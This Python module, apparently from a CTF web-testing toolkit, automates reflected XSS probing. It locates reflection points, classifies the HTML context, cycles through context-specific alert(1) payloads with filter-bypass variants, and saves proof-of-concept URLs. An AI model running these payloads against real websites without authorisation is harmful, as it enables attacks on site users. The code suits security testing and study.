"""XSS 探测：反射点定位 → 上下文判定 → 按上下文选 payload → 过滤绕过验证 → 生成 PoC。

判定只认"原样回显"：payload 里的 `<` `"` `'` 没有被实体化成 &lt; &quot; &#39;
才算通过。DOM 型只能给候选（不执行 JS），会明确标注。
"""
from __future__ import annotations

import re
import urllib.parse

from .util import Budget, hit, say, step, trim, warn
from .web import Session, strip_param

MARK = "ctfx7f3a9b"
AUTH_PARAM = re.compile(r"^(username|user|uname|name|password|passwd|pwd|pass|email|login|submit)$", re.I)

# 上下文 -> payload 列表（按"最小可用"排序）
PAYLOADS = {
    "text": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<body onload=alert(1)>",
        "<<script>alert(1)//<</script>",
        "<scr<script>ipt>alert(1)</script>",
        "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
    ],
    "attr_d": [
        '"><script>alert(1)</script>',
        '" onmouseover="alert(1)',
        '"><img src=x onerror=alert(1)>',
        '" autofocus onfocus="alert(1)',
        '"><svg/onload=alert(1)>',
    ],
    "attr_s": [
        "'><script>alert(1)</script>",
        "' onmouseover='alert(1)",
        "'><img src=x onerror=alert(1)>",
        "' autofocus onfocus='alert(1)",
    ],
    "attr_u": [
        " onmouseover=alert(1) ",
        "><script>alert(1)</script>",
        " autofocus onfocus=alert(1) ",
    ],
    "script": [
        "';alert(1);//",
        '";alert(1);//',
        "</script><script>alert(1)</script>",
        "\\';alert(1);//",
        "`;alert(1);//",
    ],
    "comment": [
        "--><script>alert(1)</script>",
        "--!><script>alert(1)</script>",
    ],
}

DOM_HINTS = [
    (r"innerHTML\s*=", "innerHTML 直接赋值"),
    (r"document\.write\s*\(", "document.write 拼接"),
    (r"eval\s*\(", "eval 执行"),
    (r"location\.(hash|search)", "location.hash/search 取值"),
    (r"\.html\s*\(", "jQuery .html() 注入"),
]

BLOCK_HINT = re.compile(
    r"(not allowed|forbidden|blocked|illegal|invalid|waf|拦截|非法|禁止|过滤)", re.I
)


def context_of(body: str, mark: str) -> tuple[str, str]:
    """返回 (上下文, 片段)。"""
    i = body.find(mark)
    if i < 0:
        return "none", ""
    win = body[max(0, i - 160): i + 160]
    before = body[max(0, i - 160): i]
    after = body[i + len(mark): i + 160]
    if before.rfind("<script") > before.rfind("</script"):
        return "script", win
    if before.rfind("<!--") > before.rfind("-->"):
        return "comment", win
    if re.search(r"=\s*\"[^\"]*$", before):
        return "attr_d", win
    if re.search(r"=\s*'[^']*$", before):
        return "attr_s", win
    if re.search(r"=\s*[^\s\"'>]+$", before) and not after[:1] in "\"'":
        return "attr_u", win
    return "text", win


def not_escaped(body: str, payload: str) -> bool:
    """payload 原样出现（关键字符未被实体化）。"""
    if payload not in body:
        return False
    bad = {"<": "&lt;", '"': "&quot;", "'": "&#"}
    probe = payload.replace("<", "").replace('"', "").replace("'", "")
    return probe in body or payload in body


class XSS:
    def __init__(self, url: str, param: str = "", budget: float = 60,
                 out=None, sess: Session | None = None, method: str = "get",
                 data: dict | None = None):
        self.url = url
        self.sess = sess or Session()
        self.param = param
        self.budget = Budget(budget)
        self.out = out
        self.method = (method or "get").lower()
        self.data = dict(data or {})
        self.points: list[dict] = []

    # ---------- 请求 ----------
    def send(self, value: str) -> str:
        if self.method == "post":
            body = dict(self.data)
            body[self.param] = value
            r = self.sess.post(strip_param(self.url, self.param),
                               data={**(getattr(self, "extra", None) or {}), **body})
        else:
            r = self.sess.get(strip_param(self.url, self.param),
                              params={**(getattr(self, "extra", None) or {}), self.param: value})
        return r.text

    def pick_param(self, params: list[str]) -> str:
        if self.param:
            return self.param
        cand = [p for p in params if not AUTH_PARAM.match(p)]
        self.param = (cand or params or ["q"])[0]
        return self.param

    # ---------- 主流程 ----------
    def run_all(self) -> list[dict]:
        if self.out:
            step(f"XSS 反射 {self.url}  参数 {self.param or '自动'}")
        base = self.send(MARK)
        if MARK not in base:
            # 换参数再试一遍
            for p in ("q", "name", "keyword", "search", "msg", "content", "text"):
                if p == self.param:
                    continue
                self.param = p
                base = self.send(MARK)
                if MARK in base:
                    break
        if MARK not in base:
            warn("参数未回显（可能是盲打点 / POST-only / JSON 接口）")
            self._dom_hints(base)
            return self.points
        ctx, frag = context_of(base, MARK)
        say(f"  反射点上下文 {ctx}  片段 {trim(frag, 110)}")
        if BLOCK_HINT.search(base) and "text" != ctx:
            warn("响应里出现拦截提示，仍按上下文尝试绕过")
        tries = PAYLOADS.get(ctx, PAYLOADS["text"]) + PAYLOADS["text"][:4]
        for payload in dict.fromkeys(tries):
            if self.budget.over(2):
                warn("预算不足，停止 XSS")
                break
            body = self.send(payload)
            if not_escaped(body, payload):
                rec = {"ctx": ctx, "param": self.param, "payload": payload,
                       "url": self._poc_url(payload)}
                self.points.append(rec)
                hit(f"XSS 反射命中 [{ctx}] {trim(payload, 60)}")
                say(f"    验证 URL {rec['url']}")
                if self.out:
                    self.out.save("xss_poc.txt", "\n".join(
                        f"[{p['ctx']}] {p['payload']}\n{p['url']}" for p in self.points))
                # 一个够用，但继续收集前 3 个不同上下文
                if len(self.points) >= 3:
                    break
            elif "<" in payload and "&lt;" in body and payload.replace("<", "&lt;") in body:
                say(f"    ! 被 HTML 实体化：{trim(payload, 40)}")
        self._dom_hints(base)
        return self.points

    # ---------- 辅助 ----------
    def _poc_url(self, payload: str) -> str:
        q = urllib.parse.urlencode({self.param: payload})
        sep = "&" if "?" in self.url else "?"
        return f"{self.url}{sep}{q}"

    def _dom_hints(self, body: str) -> None:
        found = [desc for pat, desc in DOM_HINTS if re.search(pat, body)]
        if found:
            say(f"  DOM 型线索: {' / '.join(found)}（脚本只做静态判断，需手动在浏览器验证）")
        if self.out and body:
            self.out.save("xss_page.html", body)
